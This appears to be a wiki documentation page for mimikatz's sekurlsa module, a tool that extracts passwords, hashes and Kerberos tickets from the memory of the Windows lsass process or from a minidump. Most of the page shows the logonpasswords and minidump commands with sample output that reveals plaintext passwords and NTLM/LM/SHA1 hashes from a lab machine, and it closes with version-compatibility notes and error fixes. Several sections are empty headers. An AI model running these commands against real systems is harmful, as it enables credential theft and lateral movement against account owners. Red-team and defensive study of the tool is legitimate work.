This module extracts passwords, keys, pin code, tickets from the memory of `lsass` (`Local Security Authority Subsystem Service`)  
_the process by default, or minidump!_ (see: [howto ~ get passwords by memory dump](howto-~-get-passwords-by-memory-dump) for minidump or other dumps instructions)

> Commands: [logonpasswords](#logonpasswords), [tickets](#tickets), [pth](#pth), [credman](#credman), [dpapi](#dpapi), [minidump](#minidump), [process](#process), [searchpasswords](#searchpasswords), [msv](#msv), [wdigest](#wdigest), [kerberos](#kerberos), [tspkg](#tspkg), [livessp](#livessp), [ssp](#ssp), 

## logonpasswords

```
mimikatz # sekurlsa::logonpasswords

Authentication Id : 0 ; 88038 (00000000:000157e6)
Session           : Interactive from 1
User Name         : Gentil Kiwi
Domain            : vm-w7-ult
SID               : S-1-5-21-2044528444-627255920-3055224092-1000
        msv :
         [00000003] Primary
         * Username : Gentil Kiwi
         * Domain   : vm-w7-ult
         * LM       : d0e9aee149655a6075e4540af1f22d3b
         * NTLM     : cc36cf7a8514893efccd332446158b1a
         * SHA1     : a299912f3dc7cf0023aef8e4361abfc03e9a8c30
        tspkg :
         * Username : Gentil Kiwi
         * Domain   : vm-w7-ult
         * Password : waza1234/
        wdigest :
         * Username : Gentil Kiwi
         * Domain   : vm-w7-ult
         * Password : waza1234/
        kerberos :
         * Username : Gentil Kiwi
         * Domain   : vm-w7-ult
         * Password : waza1234/
        ssp :
         [00000000]
         * Username : admin
         * Domain   : nas
         * Password : anotherpassword
        credman :
         [00000000]
         * Username : nas\admin
         * Domain   : nas.chocolate.local
         * Password : anotherpassword
```

## tickets
## pth
## credman
## dpapi
## minidump

```
mimikatz # sekurlsa::minidump lsass.dmp
Switch to MINIDUMP : 'lsass.dmp'

mimikatz # sekurlsa::logonpasswords
Opening : 'lsass.dmp' file for minidump...

Authentication Id : 0 ; 88038 (00000000:000157e6)
Session           : Interactive from 1
User Name         : Gentil Kiwi
Domain            : vm-w7-ult
SID               : S-1-5-21-2044528444-627255920-3055224092-1000
        msv :
         [00000003] Primary
         * Username : Gentil Kiwi
         * Domain   : vm-w7-ult
         * LM       : d0e9aee149655a6075e4540af1f22d3b
         * NTLM     : cc36cf7a8514893efccd332446158b1a
         * SHA1     : a299912f3dc7cf0023aef8e4361abfc03e9a8c30
...
````

**Remark:**

Dump from   | Works on
----------- | ---------------------------------
NT 5 - x86  | NT 5 - x86
NT 5 - x64  | NT 5 - x64
NT 6 - x86  | NT 6 - x86/x64 _(`mimikatz x86`)_
NT 6 - x64  | NT 6 - x64

**Some errors:**
* `ERROR kuhl_m_sekurlsa_acquireLSA ; Minidump pInfos->MajorVersion (A) != MIMIKATZ_NT_MAJOR_VERSION (B)`  
  You try to open minidump from a Windows NT of another major version (_NT5_ vs _NT6_).
* `ERROR kuhl_m_sekurlsa_acquireLSA ; Minidump pInfos->ProcessorArchitecture (A) != PROCESSOR_ARCHITECTURE_xxx (B)`  
  You try to open minidump from a Windows NT of another architecture (_x86_ vs _x64_).
* `ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000002)`  
  The minidump file is not found (check path).


## process
## searchpasswords
## msv
## wdigest
## kerberos
## tspkg
## livessp
## ssp